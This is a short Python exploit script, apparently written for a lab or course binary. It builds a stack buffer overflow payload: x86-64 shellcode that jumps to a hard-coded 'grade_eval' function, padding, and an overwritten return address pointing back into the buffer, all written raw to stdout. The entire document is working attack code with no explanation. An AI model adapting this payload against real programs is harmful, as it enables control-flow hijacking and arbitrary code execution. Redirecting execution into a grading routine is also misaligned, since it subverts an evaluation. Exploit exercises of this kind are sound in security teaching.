import sys                                                                              
                                                                                        
offset = 24                                                                             
buf_addr = 0x721000800fd0                                                               
grade_eval_addr = 0x401a87                                                              
shellcode = b'\x48\xb8' + grade_eval_addr.to_bytes(8, byteorder='little') + b'\xff\xe0' 
                                                                                        
payload = shellcode + b"A" * (offset - len(shellcode))                                  
payload += buf_addr.to_bytes(8, byteorder='little')                                     
                                                                                        
sys.stdout.buffer.write(payload)
